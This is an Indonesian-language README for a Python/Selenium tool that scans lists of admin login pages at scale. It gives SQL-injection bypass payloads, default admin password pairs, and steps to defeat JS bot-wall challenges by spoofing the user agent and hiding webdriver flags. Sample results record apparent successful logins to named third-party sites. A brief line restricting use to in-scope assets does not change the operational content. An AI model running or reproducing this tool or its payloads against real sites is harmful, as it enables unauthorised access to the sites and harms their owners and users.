# auth_bypass.py — login bypass tester (hanya melaporkan temuan terbukti)

Tool untuk menguji login bypass pada halaman admin login. Bentuk form dideteksi dulu,
payload dipilih per bentuk, lalu sebuah temuan **baru dicatat kalau lolos dua bukti**:
path terlindungi benar-benar terbuka, dan bypass-nya bisa diulang dari sesi cookie baru.

Prinsip output: `result.txt` hanya berisi URL yang terbukti bisa login. Tidak ada status
"mungkin" — yang tidak lolos dua bukti tidak ditulis sama sekali.

Dua jenis temuan yang dilaporkan:

```
SQLI_BYPASS        bypass lewat payload SQLi di form login
CREDENTIAL_BYPASS  login nyata lewat kredensial default (admin:admin123)
```

---

## 1. Aturan bukti (inti anti false-positive)

Sebuah URL masuk `result.txt` hanya kalau **keduanya** lolos:

```
1. VERIFY      GET path terlindungi di sesi yang sama
               -> tidak ada form login
               -> bukan halaman error (404/500/forbidden ditolak)
               -> ADA bukti positif: link logout, atau nav/menu admin

2. REPRODUCE   cookie + localStorage dibersihkan, payload dikirim ulang
               -> berhasil lagi, dengan marker positif (logout)
               -> verify diulang sekali lagi setelah reproduce
```

Yang tidak lolos salah satu = `NO_BYPASS`, tidak ditulis, tidak muncul sebagai "suspect".
Halaman 404 yang tidak punya form login **tidak** dihitung sebagai sesi aktif — itu
kesalahan yang paling sering membuat tool lain melaporkan temuan palsu.

Tambahan pengaman:

- **Negatif-kontrol** — sebelum menembak, tool mengirim kredensial ngawur dan merekam
  sidik halaman gagal. Hasil dianggap sukses hanya kalau sidiknya berbeda dari halaman gagal itu.
- **`settle()`** — klasifikasi tidak menilai halaman yang masih transisi (readyState selesai
  + ukuran body stabil). Tanpa ini, halaman kosong saat navigasi terbaca sebagai "login sukses".
- **`fill_field()`** — isi field lalu **baca balik** nilainya. Tanpa readback, isian bisa
  terhapus oleh load lanjutan dan POST terkirim kosong.
- **Scope field** — input diambil dari form/container yang memuat password, bukan input
  teks pertama di halaman (kotak search / newsletter tidak pernah terisi payload).
- **JS bot-wall** — interstitial `One moment, please...` (challenge `wsidchk`, umum di
  LiteSpeed/openresty) dilewati oleh browser, bukan dibuang sebagai `no_form`. UA Chrome
  headless di-override karena challenge menolak UA yang mengandung `headless`. Detail di §3.

---

## 2. Instalasi

Tool ini **satu file Python**, jalan di Windows (`py`) maupun Linux (`python3`).

```bash
pip install requests beautifulsoup4 selenium termcolor urllib3
```

Atau dari `requirements.txt`:

```bash
pip install -r requirements.txt
```

Dependensi juga di-install otomatis di awal run kalau hilang (butuh internet) —
`install_requirements()` dipanggil **sebelum** pre-screen, jadi kalau pip gagal kamu
melihat pesan yang jelas, bukan "semua target mati".

**Chrome:** tool memakai Selenium + ChromeDriver biasa — bukan Playwright. Kalau Chrome
sudah terpasang (Windows/macOS/Linux), tidak perlu apa-apa lagi: Selenium Manager
menemukan Chrome dan mengunduh chromedriver yang cocok secara otomatis.

Flag `--binary` dan `--driver` hanya perlu kalau:

- Chrome terpasang di lokasi non-standar → `--binary "/path/ke/chrome"`
- auto-download driver gagal atau versinya tidak sepadan → `--driver "/path/ke/chromedriver"`

Cek cepat: `chrome --version` dan `chromedriver --version` harus **major yang sama**.

### Linux tanpa root

Di WSL/container yang tidak punya akses apt, Chrome butuh beberapa `.so`. Ekstrak ke
`$HOME` lalu arahkan `LD_LIBRARY_PATH`:

```bash
mkdir -p ~/libs/chrome-deps/debs && cd ~/libs/chrome-deps/debs
apt-get download libnss3 libnspr4 libasound2t64 libatk1.0-0t64 libatk-bridge2.0-0t64 \
  libcups2t64 libdrm2 libgbm1 libpango-1.0-0 libpangocairo-1.0-0 libxkbcommon0 \
  libxcomposite1 libxdamage1 libxfixes3 libxrandr2 libcairo2 libatspi2.0-0t64 \
  libx11-6 libxcb1 libxext6 libxrender1 libxau6 libxdmcp6 libbsd0 libmd0 libffi8 \
  libpixman-1-0 libfontconfig1 libfreetype6 libpng16-16t64 libbrotli1 libbz2-1.0 \
  liblzma5 libzstd1 libthai0 libdatrie1 libgraphite2-3 libharfbuzz0b libglib2.0-0t64 \
  libdbus-1-3 libexpat1
for d in *.deb; do dpkg -x "$d" ../lib; done

export LD_LIBRARY_PATH=$HOME/libs/chrome-deps/usr/lib/x86_64-linux-gnu:$LD_LIBRARY_PATH

---

## 3. Cara kerja

```
Daftar URL
   │
   ├─ PRE-SCREEN (HTTP GET, 20 thread, tanpa kredensial) — selalu aktif
   │    403/429/503          -> blocked   (tidak diuji, bukan aman)
   │    404/410/5xx/body<300B -> dead
   │    JS bot-wall           -> probe (browser menyelesaikan challange)
   │    gate passkey          -> passkey_gate (dilewati, kecuali --passkey)
   │    panel tanpa login     -> open_panel (cek manual)
   │    bukan form login      -> no_form
   │    bentuk login          -> diuji di browser
   │
   ├─ BROWSER (satu Chrome per host, -t host paralel)
   │    0. clear_wall       -> tunggu interstitial selesai (maks 30s)
   │    1. negatif-kontrol  -> sidik halaman gagal
   │    2. payload per bentuk (budget SQLi = --max-attempts - 6)
   │    3. klasifikasi       -> password hilang? beda dari halaman gagal? marker sesi?
   │    4. VERIFY            -> path terlindungi + bukti positif
   │    5. REPRODUCE         -> ulangi dari sesi bersih
   │    6. credential guess  -> 6 pasang admin:* (SELALU dijalankan, slot terpisah)
   │
   └─ CONFIRMED -> ditulis ke result.txt + hits.tsv
```

Konsumsi request per target ≈ `1 + max-attempts`, ditambah 3–5 request verifikasi hanya
kalau ada kandidat.

### JS bot-wall (LiteSpeed / openresty / Imunify)

Banyak panel admin Indonesia duduk di belakang interstitial `One moment, please...`
(challenge `wsidchk` / `wssplashchk`). Ciri yang harus dikenali:

- **Semua path menjawab halaman ~12 KB yang sama** — `/.env`, `/robots.txt`, `/admin/login.php`
  identik. Status `200` dan ukuran body tidak berarti apa pun.
- HTTP polos **tidak akan pernah lolos**; hanya browser yang menyelesaikan challenge (~6 detik).

Tool menangani ini di tiga tempat:

| Lapisan | Yang dilakukan |
|---|---|
| **Pre-screen** | `WALL_TITLE_RE` / `WALL_BODY_RE` mendeteksi wall → status `probe`, bukan `no_form`. Tanpa ini 3 dari 7 target dibuang sebelum browser jalan. |
| **Browser: UA** | `--user-agent` di-override ke UA Windows normal. Chrome headless asli melaporkan `HeadlessChrome/...`, dan challenge memeriksa `/headless|bytespider/i.test(navigator.userAgent)` lalu mencatat `failedChecks` — wall **tidak akan pernah lewat**. |
| **Browser: wait** | `clear_wall()` menunggu maks 30 detik sampai judul keluar dari `One moment` dan field password muncul. Dipanggil di `goto()`, `verify_protected()`, dan `classify_outcome()`. |

`navigator.webdriver` juga dihapus lewat CDP (`webdriverCheck` adalah check pertama
challenge). **Jangan** tambahkan spoof `navigator.plugins` — challenge juga memeriksa
`PluginArray.prototype === navigator.plugins.__proto__`, jadi menggantinya dengan array
biasa justru membuat `pluginArraySpoofing` gagal dan wall makin kuat.


---

## 4. Bentuk form yang dikenali

| Shape | Ciri | Perilaku |
|---|---|---|
| `user_pass` | field identitas (`username/user/login/...`) + password | payload pasangan |
| `email_pass` | `type=email` + password | payload pasangan |
| `phone_pass` | `type=tel` / nama `phone/mobile/hp/nomor` + password | payload pasangan |
| `password_only` | satu field `name=password/pwd/pw` | payload satu field |
| `passkey_only` | satu field `name=passkey/admin_pass/pin` (+ hidden `action=unlock`) | dilewati jadi `passkey_gate` |
| `phone_only` | hanya nomor telepon (login OTP/SMS) | `no_form` |
| `otp_only` | hanya field `otp/code/token` | `no_form` |
| `user_only` | hanya username (step-1 dari 2-step) | `no_form` |
| `no_form` | tanpa form login | `no_form` (kecuali ada jejak SPA → masuk browser) |
| `not_login` | registrasi / newsletter / kontak / produk | `no_form` |
| `open_panel` | ≥3 form aksi (`delete/toggle/save/edit`) tanpa form login | `open_panel` |
| `unknown` | ada field tapi tidak cocok pola | `no_form` |

Ditangani juga: halaman **tanpa `<form>`** yang tetap punya `input email` + `input
name="password"` bertipe `text` (panel custom rusak). Submit-nya lewat klik tombol
container atau tombol Enter.

---

## 5. Payload

`user_pass` / `email_pass` / `phone_pass` (10 pasang, dipotong `--max-attempts`):

```
' OR 1=1 LIMIT 1 -- -+    ' or ''='        ' OR '1'='1' -- -
admin'-- -                admin'#           admin'/*
') OR ('1'='1             " OR "1"="1      \' OR 1=1 -- -
' OR 1=1#
```

`password_only` / `passkey_only` (satu field):

```
' OR 1=1 LIMIT 1 -- -+    ' OR '1'='1' -- -    ' or ''='
' OR 1=1#                 admin'-- -            '='
```

Dengan `--passkey`: ditambah nilai default `admin`, `123456`, `password`, `passkey`,
`admin123`, `unlock`.

Credential guessing (selalu aktif, maksimal 6 pasang, **slot terpisah dari SQLi**):

```
admin:admin123    admin:123456     admin:admin
admin:password    admin:12345678   admin:(kosong)
```

Slot SQLi = `--max-attempts - 6`, slot kredensial = 6. Dulu budget 10 habis dipakai 10
payload SQLi sehingga credential guessing **tidak pernah dieksekusi sama sekali** — dan
dua credential yang justru valid (`admin:admin123`, `admin:123456`) tidak pernah dicoba.

Varian `email_pass` memakai `admin@example.com` / `admin@admin.com` / `admin@gmail.com`,
`phone_pass` memakai nomor telepon contoh. Kalau salah satunya benar, itu login nyata dan
ikut ditulis sebagai `CREDENTIAL_BYPASS`.

---

## 6. Status (hanya `confirmed` yang ditulis)

| Status | Arti |
|---|---|
| `confirmed` | Lolos verify + reproduce. **Ditulis ke result.txt** |
| `no_bypass` | Semua payload + kredensial dalam budget gagal |
| `blocked` | HTTP 403/429/503 atau challenge WAF — belum teruji, bukan aman |
| `passkey_gate` | Gate passkey lokal; dilewati kecuali `--passkey` |
| `open_panel` | Panel tanpa form login — cek manual, mungkin memang tanpa auth |
| `no_form` | Bukan form login (newsletter, OTP-only, 2-step, SPA tanpa form) |
| `dead` | 404/410/5xx/body < 300 B/tidak bisa connect |
| `error` | Kegagalan teknis (driver, timeout tak terduga) |

Status `confirmed` dipecah dua di output, berdasar payload pemenangnya:

| Status di result.txt | Kapan |
|---|---|
| `SQLI_BYPASS` | Menang lewat payload SQLi (`' OR 1=1 LIMIT 1 -- -+`, `' or ''='`, dst) |
| `CREDENTIAL_BYPASS` | Menang lewat kredensial default (`admin:admin123`) |

---

## 7. Flag

Hanya 13 flag. Perilaku yang dulu bisa dimatikan sekarang **selalu aktif** (pre-screen,
verify, reproduce, credential guessing, captcha-aware) supaya tidak ada tombol yang bisa
menurunkan akurasi.

| Flag | Argumen | Default | Efek |
|---|---|---|---|
| `-u`, `--url` | URL | — | Uji satu target |
| `-l`, `--list` | file | — | File daftar target, satu URL per baris |
| `--dry-run` | — | mati | Pre-screen saja, tanpa browser. Cetak ringkasan bentuk + jumlah layak uji |
| `-t`, `--threads` | int | `4` | Jumlah host paralel (= jumlah Chrome) |
| `--delay` | float | `2.0` | Jeda dasar per langkah; jitter acak `0.6×`–`1.4×` nilai ini (default 1.2–2.8s) |
| `--max-attempts` | int | `10` | Budget percobaan per target. **Slot SQLi = nilai ini − 6, sisanya 6 untuk kredensial.** Jangan turunkan di bawah 7. |
| `--max-targets` | int | `0` | Batasi jumlah URL diproses (`0` = semua) |
| `--per-host` | int | `3` | Maks URL per host yang diuji |
| `--passkey` | — | mati | Ikut menguji gate passkey (payload SQLi satu field + nilai default) |
| `--show` | — | mati | Tampilkan jendela Chrome (grid otomatis), bukan headless |
| `--insecure` | — | mati | Abaikan cert invalid + web-security off. Hanya untuk lab / proxy MITM sendiri |
| `--binary` | path | env `CHROME_BINARY` | Path binary Chrome/Chromium non-standar |
| `--driver` | path | env `CHROMEDRIVER` | Path chromedriver; melewati auto-detect |

### Environment variable

| Variabel | Efek |
|---|---|
| `CHROME_BINARY` | Default untuk `--binary` |
| `CHROMEDRIVER` | Default untuk `--driver` |
| `AUTH_BYPASS_RUNDIR` | Folder output (default: folder kerja sekarang) |

### Konstanta internal (ubah di file)

| Konstanta | Nilai | Fungsi |
|---|---|---|
| `PAGE_TIMEOUT` | `22` | Timeout page load (detik) |
| `SUBMIT_WAIT` | `7.0` | Batas tunggu hasil submit |
| `PRESCREEN_TIMEOUT` | `10` | Timeout pre-screen per URL |
| `PRESCREEN_WORKERS` | `20` | Thread paralel pre-screen |
| `CRED_GUESS_MAX` | `6` | Maks pasangan kredensial default **dan** slot budget yang dialokasikan untuknya |
| `WALL_WAIT` | `30` | Batas tunggu JS bot-wall selesai (detik). Naikkan kalau host lambat |
| `WALL_POLL` | `0.5` | Interval polling status halaman saat menunggu wall |

---

## 8. Contoh

**Lihat dulu bentuk form-nya, tanpa browser** — 2 detik, wajib sebelum run penuh:

```bash
py auth_bypass.py -l list.txt --dry-run
```

Keluaran yang benar untuk 7 URL:

```
 pre-screen : selesai 2s -> 7 layak uji
layak uji: user_pass=4, JS=3
```

`JS=3` artinya 3 host di balik bot-wall dan akan dilewatkan ke browser. Kalau kamu lihat
`dilewati: no_form=3`, versi tool kamu masih yang lama.

**Run normal** (7 target, 4 paralel):

```bash
py auth_bypass.py -l list.txt -t 4 --verbose
```

**Lewat `.bat` di Windows** — konsol bersih dari noise Chrome:

```bat
auth_bypass.bat -l list.txt -t 4 --verbose
```

**Satu target, browser terlihat** (untuk debugging):

```bash
py auth_bypass.py -u https://host/admin/login.php --show
```

**Host rapuh / shared hosting** (paling sopan):

```bash
py auth_bypass.py -l list.txt -t 1 --per-host 1 --delay 6 --max-attempts 10
```

**Triage cepat 50 target pertama:**

```bash
py auth_bypass.py -l list.txt --max-targets 50 -t 6 --max-attempts 10
```

**Host dengan cert invalid / proxy MITM sendiri:**

```bash
py auth_bypass.py -u https://host/admin/login.php --insecure
```

**Target di Linux tanpa root** (Chrome dari cache Playwright):

```bash
LD_LIBRARY_PATH=$HOME/libs/chrome-deps/usr/lib/x86_64-linux-gnu \
py auth_bypass.py -l list.txt -t 4 \
  --binary $HOME/.cache/ms-playwright/chromium-1255/chrome-linux64/chrome
```

**`--max-attempts` jangan diturunkan di bawah 7.** Slot SQLi = `max-attempts - 6`; dengan
`--max-attempts 5` slot SQLi jadi `1` dan hanya payload pertama yang dicoba, padahal
host seperti thebridgere menolak payload pertama (406) dan baru tembus di payload kedua.

---

## 9. Output

Dua file di folder kerja (atau `AUTH_BYPASS_RUNDIR`), keduanya ditulis ulang bersih tiap
run:

### `result.txt` — format blok, untuk dibaca manusia

```
 Date: 2026-12-08 21:55:29
 Status: SQLI_BYPASS
 Target: https://yoursclub.org/console/login.php
 Payload: ' OR 1=1 LIMIT 1 -- -+
 Final URL: https://yoursclub.org/console/
 Title: Dashboard - YOURS MADHUPUR
 Bukti: marker autentikasi terlihat
=============================================

 Date: 2026-12-08 22:00:12
 Status: CREDENTIAL_BYPASS
 Target: https://thescreeningroommiami.com/control/login.php
 Payload: admin:123456
 Final URL: https://thescreeningroommiami.com/control/
 Title: The Screening Room - Dashboard
 Bukti: marker autentikasi terlihat
=============================================
```

### `hits.tsv` — satu baris per temuan, untuk diproses skrip

Dipisah TAB, urutan:

```
waktu <TAB> status <TAB> target <TAB> payload <TAB> final_url <TAB> title <TAB> bukti
```

Ambil hanya URL-nya:

```bash
cut -f3 hits.tsv
```

Ambil hanya yang SQLi:

```bash
awk -F'	' '$2=="SQLI_BYPASS"{print $3"	"$4}' hits.tsv
```

Tidak ada `result.jsonl`, tidak ada `prescreen.tsv`, dan console hanya mencetak
ringkasan awal, baris `HIT` untuk temuan, dan rekap akhir.

---

## 10. Format file input

Satu URL per baris; URL absolut (skema `https://` ditambahkan kalau tidak ada). Baris
kosong dan `#komentar` dilewati, duplikat dibuang, maksimal `--per-host` URL per host.

```
https://a.com/admin
https://a.com/admin/login.php
http://b.com:7002/adminlogin/privilege.php?act=login
# komentar
```

Output `admin_finder_sqli.py` (`results_admin_finder.txt`) bisa langsung dipakai.

---

## 11. Troubleshooting

**`no_form` padahal halamannya jelas ada form login**
Cek judulnya di `--dry-run`. Kalau `One moment, please...` / `Just a moment...`, host itu
di belakang **JS bot-wall** — tool sudah menandainya `probe` dan browser menyelesaikannya.
Kalau tetap `no_form` setelah run browser, wall tidak lewat dalam 30 detik: naikkan
`WALL_WAIT` di file, atau jalankan `--show` untuk melihat apa yang sebenarnya dimuat.

**HIT tidak muncul padahal manual bisa bypass**
Tiga penyebab yang paling sering, urut:

1. **Payload yang salah** — `' OR 1=1 LIMIT 1 -- -+` kena WAF (406) di sebagian host;
   `' or ''='` justru tembus. Tool mencoba keduanya, tapi kalau `--max-attempts` kecil
   (mis. `5`) slot SQLi terpotong jadi `-1` dan `' or ''='` tidak pernah dicoba.
   Pakai `--max-attempts 10` (default) atau lebih.
2. **Form butuh kredensial, bukan SQLi** — itu jalur `CREDENTIAL_BYPASS`. Kalau
   `admin:admin123` tidak ada di daftar host itu, perlu tambah manual.
3. **Marker sesi tidak dikenali** — aplikasi redirect ke dashboard tanpa link
   `logout`/nav. Tool butuh bukti positif; buka `--show` dan lihat halaman akhirnya.

**`blocked`**
WAF/rate limit. Naikkan `--delay`, turunkan `-t`, jangan diulang cepat.

**`session not created: This version of ChromeDriver only supports Chrome version N`**
Versi driver ≠ Chrome. Unduh driver yang major-nya sama, jalankan dengan `--driver`.

**`driver auto-download gagal`**
Tool tetap mencoba lewat Selenium Manager. Kalau tetap gagal, pakai `--driver` manual.

**`requests/bs4 tidak terpasang`**
Sekarang dependensi dipasang **sebelum** pre-screen (`install_requirements()` dipanggil di
awal `main()`), jadi kegagalan dependensi tidak lagi menyamar sebagai "semua target mati".
Kalau pip gagal, install manual: `pip install requests beautifulsoup4`.

**Semua target `passkey_gate`**
Target memang keluarga gate passkey (`*.shop/admin.php`, hidden `action=unlock`, field
`passkey`). Pakai `--passkey` kalau mau tetap diuji.

**Tidak ada temuan sama sekali**
Itu hasil yang sah. Cek `--dry-run`: kalau sebagian besar `no_form`/`dead`, daftarnya
memang tidak berisi form login yang bisa diuji. Naikkan `--max-attempts`, atau jalankan
`--show` untuk satu target guna melihat apa yang dilakukan tool.

**Tool terasa lambat**
~1.3–1.7s kerja per attempt ditambah jitter `--delay`. Total waktu ditentukan jumlah
target yang lolos pre-screen, bukan jumlah baris file. Target bot-wall menambah ~6–8s
untuk challenge. Untuk temuan, biayanya naik karena tiap kandidat menjalankan
verify + reproduce.

---

## 12. Batas operasional

- Hanya GET dan submit form login. Tidak menyentuh endpoint lain, tidak menulis data.
- Credential guessing 6 pasangan umum — bukan brute force. Untuk wordlist besar, tool lain.
- Budget payload per target dibatasi `--max-attempts`; `blocked` tidak diulang paksa.
- `--insecure` mematikan proteksi TLS browser — hanya untuk lab atau proxy milik sendiri.
- Tool ini tidak menyimpan kredensial valid yang ditemukan; yang ditulis hanya URL,
  payload/credential yang dipakai, dan buktinya.

---

## 13. Berkas

| File | Fungsi |
|---|---|
| `auth_bypass.py` | Tool utama |
| `auth_bypass.bat` | Wrapper Windows — konsol bersih dari noise Chrome (`2>nul`) |
| `list.txt` | Daftar target (URL absolut, satu per baris) |
| `requirements.txt` | `selenium`, `termcolor`, `requests`, `beautifulsoup4`, `urllib3` |
| `result.txt` | Output — format blok, satu blok per temuan terverifikasi |
| `hits.tsv` | Output — satu baris per temuan, dipisah TAB, untuk diproses skrip |
| `README.md` | Dokumentasi ini |
| `catatan.md` | Catatan singkat alur kerja (admin_finder → list.txt → auth_bypass) |

### Regresi cepat (tanpa menyentuh host nyata)

Run 7 URL yang sudah diketahui hasilnya:

```bash
py auth_bypass.py -l list.txt --dry-run
```

Harapan: `7 layak uji`, `user_pass=4, JS=3` (3 host di balik bot-wall, dikenali sebagai
`probe` bukan `no_form`).

```bash
py auth_bypass.py -l list.txt -t 4 --verbose
```

Harapan: `7 target, 7 temuan terverifikasi, status confirmed=7` di Windows,
dan `7/7` di Linux dengan `--binary` Chrome Playwright + `LD_LIBRARY_PATH`.

Kalau yang muncul `confirmed=2` atau `no_form=3`, versi tool kamu masih yang lama —
update dari repo. Jika `confirmed=6 no_form=1`, kemungkinan bot-wall satu host tidak
lewat dalam 30 detik: naikkan `WALL_WAIT` di file, atau jalankan `--show` ke host itu
untuk melihat apa yang sebenarnya dimuat.

---

## 14. Penggunaan

Dipakai hanya pada aset dalam lingkup pengujian. Tool tidak mengirim kredensial valid apa
pun secara default — semua payload bersifat uji, dan sebuah URL hanya dilaporkan setelah
dua bukti lolos.